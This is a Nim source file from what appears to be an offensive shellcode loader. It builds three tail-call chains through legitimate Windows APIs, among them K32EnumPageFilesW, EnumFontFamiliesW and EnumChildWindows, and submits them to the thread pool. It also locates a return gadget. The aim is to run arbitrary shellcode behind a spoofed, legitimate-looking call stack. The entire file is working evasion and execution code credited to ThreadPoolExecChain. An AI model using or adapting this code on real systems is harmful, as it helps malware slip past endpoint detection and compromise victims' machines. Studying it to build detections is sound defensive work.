#═══════════════════════════════════════════════════════════════
# TAIL-CALL CHAIN EXECUTION
#═══════════════════════════════════════════════════════════════
# Executes shellcode via REAL tail-call chains using thread pool
# Based on ThreadPoolExecChain by @d_ept
#
# Chain: ThreadPool → FirstCallback → WinAPI1 → GenericCallback → WinAPI2 → LastCallback → Shellcode
# Uses jmp (tail call) to create artificial call stacks through LEGITIMATE Windows APIs
#═══════════════════════════════════════════════════════════════

when USE_TAIL_CALL_CHAIN:
  import winim/lean
  import random
  when defined(VERBOSE):
    import strformat

  # Note: FFI bindings to original ThreadPoolExecChain assembly (libcallback.lib)
  # are already included from evasion/callstack_spoof_ffi.nim

  #═══════════════════════════════════════════════════════════════
  # CHAIN BUILDING - Multiple Windows API hops
  #═══════════════════════════════════════════════════════════════

  type
    ChainType = enum
      Chain0,  # K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
      Chain1,  # InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
      Chain2   # EnumChildWindows → EnumDisplayMonitors → Shellcode

  # Global storage for shellcode pointer (needed for double-dereference in LastCallback)
  var g_shellcodePtr: pointer

  # Global storage for Chain1 (InitOnceExecuteOnce) - must persist after function returns
  var g_initOnce: INIT_ONCE
  var g_lpContext: pointer

  proc buildChain0*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hKernel32 = LoadLibraryA("kernel32.dll")
    let hGdi32 = LoadLibraryA("gdi32.dll")

    if hKernel32 == 0 or hGdi32 == 0:
      return 0

    let pK32EnumPageFilesW = GetProcAddress(hKernel32, "K32EnumPageFilesW")
    let pEnumFontFamiliesW = GetProcAddress(hGdi32, "EnumFontFamiliesW")

    if pK32EnumPageFilesW == nil or pEnumFontFamiliesW == nil:
      return 0

    # WorkItem 0: K32EnumPageFilesW (calls GenericCallback as callback)
    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pK32EnumPageFilesW)
    item0.retAddress = nil
    item0.argc = 2
    item0.args[0] = GenericCallback()  # Callback
    item0.args[1] = nil  # pContext = NULL

    # WorkItem 1: EnumFontFamiliesW (calls LastCallback as callback)
    let hDC = GetDC(cast[HWND](0))
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumFontFamiliesW)
    item1.retAddress = nil
    item1.argc = 4
    item1.args[0] = cast[pointer](hDC)  # hdc
    item1.args[1] = nil  # lpLogfont = NULL (all fonts)
    item1.args[2] = LastCallback()  # Callback = LastCallback
    item1.args[3] = nil  # lParam = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  proc buildChain1*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hKernel32 = LoadLibraryA("kernel32.dll")

    if hKernel32 == 0:
      return 0

    let pInitOnceExecuteOnce = GetProcAddress(hKernel32, "InitOnceExecuteOnce")
    let pEnumUILanguagesW = GetProcAddress(hKernel32, "EnumUILanguagesW")

    if pInitOnceExecuteOnce == nil or pEnumUILanguagesW == nil:
      return 0

    # WorkItem 0: InitOnceExecuteOnce (calls GenericCallback as callback)
    # Use global variables so they persist after function returns!
    g_initOnce.Ptr = nil
    g_lpContext = nil

    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pInitOnceExecuteOnce)
    item0.retAddress = nil
    item0.argc = 4
    item0.args[0] = addr g_initOnce  # InitOnce (global!)
    item0.args[1] = GenericCallback()  # Callback
    item0.args[2] = nil  # Parameter = NULL
    item0.args[3] = addr g_lpContext  # Context (global!)

    # WorkItem 1: EnumUILanguagesW (calls LastCallback as callback)
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumUILanguagesW)
    item1.retAddress = nil
    item1.argc = 3
    item1.args[0] = LastCallback()  # Callback = LastCallback
    item1.args[1] = cast[pointer](0x08'u64)  # dwFlags = MUI_LANGUAGE_ID
    item1.args[2] = nil  # lParam = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  proc buildChain2*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hUser32 = LoadLibraryA("user32.dll")

    if hUser32 == 0:
      return 0

    let pEnumChildWindows = GetProcAddress(hUser32, "EnumChildWindows")
    let pEnumDisplayMonitors = GetProcAddress(hUser32, "EnumDisplayMonitors")

    if pEnumChildWindows == nil or pEnumDisplayMonitors == nil:
      return 0

    # WorkItem 0: EnumChildWindows (calls GenericCallback as callback)
    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pEnumChildWindows)
    item0.retAddress = nil
    item0.argc = 3
    item0.args[0] = cast[pointer](0'u64)  # hwndParent = NULL (desktop)
    item0.args[1] = GenericCallback()  # Callback
    item0.args[2] = nil  # lParam = NULL

    # WorkItem 1: EnumDisplayMonitors (calls LastCallback as callback)
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumDisplayMonitors)
    item1.retAddress = nil
    item1.argc = 4
    item1.args[0] = nil  # hdc = NULL
    item1.args[1] = nil  # lprcClip = NULL
    item1.args[2] = LastCallback()  # Callback = LastCallback
    item1.args[3] = nil  # dwData = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  #═══════════════════════════════════════════════════════════════
  # EXECUTION
  #═══════════════════════════════════════════════════════════════

  proc executeViaTailCallChain*(shellcodeAddr: pointer, shellcodeSize: int): bool =
    ## Executes shellcode via REAL tail-call chains through legitimate Windows APIs
    ##
    ## Chains through 2 Windows APIs before executing shellcode:
    ##   Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
    ##   Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
    ##   Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode
    ##
    ## Each API calls the next via GenericCallback/LastCallback (tail call), creating legitimate callstacks!

    when defined(VERBOSE):
      echo "═══════════════════════════════════════════════════════════════"
      echo "[*] TAIL-CALL CHAIN EXECUTION (REAL CHAINING!)"
      echo "═══════════════════════════════════════════════════════════════"
      echo &"    Shellcode address: 0x{cast[int](shellcodeAddr):X}"
      echo &"    Shellcode size: {shellcodeSize} bytes"

    # Step 1: Find gadget (REQUIRED for return value capture in LastCallback)
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 1: Gadget Discovery (REQUIRED for chaining)"
      echo "[*] Pre-loading wininet.dll..."
    discard LoadLibraryA("wininet.dll")

    let gadgetAddr = findGadgetMultiDll()
    if gadgetAddr == nil:
      when defined(VERBOSE):
        echo "[!] Gadget not found - cannot build chains!"
      return false

    when defined(VERBOSE):
      echo &"[+] Gadget found at 0x{cast[int](gadgetAddr):X}"

    # Step 2: Build chain (randomly select one)
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 2: Chain Construction (Selecting random chain...)"

    # Randomly select chain (0-2)
    randomize()
    let chainType = cast[ChainType](rand(2))  # 0-2

    # Allocate 3 work items for chain (2 enum APIs + 1 shellcode)
    let workItems = allocWorkItems(3)
    if workItems == nil:
      when defined(VERBOSE):
        echo "[!] Failed to allocate work items"
      return false

    # Build selected chain
    var chainDepth = 0
    case chainType:
    of Chain0:
      chainDepth = buildChain0(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode"
    of Chain1:
      chainDepth = buildChain1(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode"
    of Chain2:
      chainDepth = buildChain2(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode"

    if chainDepth == 0:
      when defined(VERBOSE):
        echo "[!] Failed to build chain"
      freeWorkItems(workItems)
      return false

    when defined(VERBOSE):
      echo &"[+] Chain depth: {chainDepth} work items (2 enum APIs + shellcode)"

    # Step 3: Execute via thread pool
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 3: Thread Pool Submission"

    let success = executeChain(workItems, chainDepth, cast[PTP_WORK_CALLBACK](FirstCallback()))

    if not success:
      when defined(VERBOSE):
        echo "[!] Chain execution failed"
      freeWorkItems(workItems)
      return false

    return success
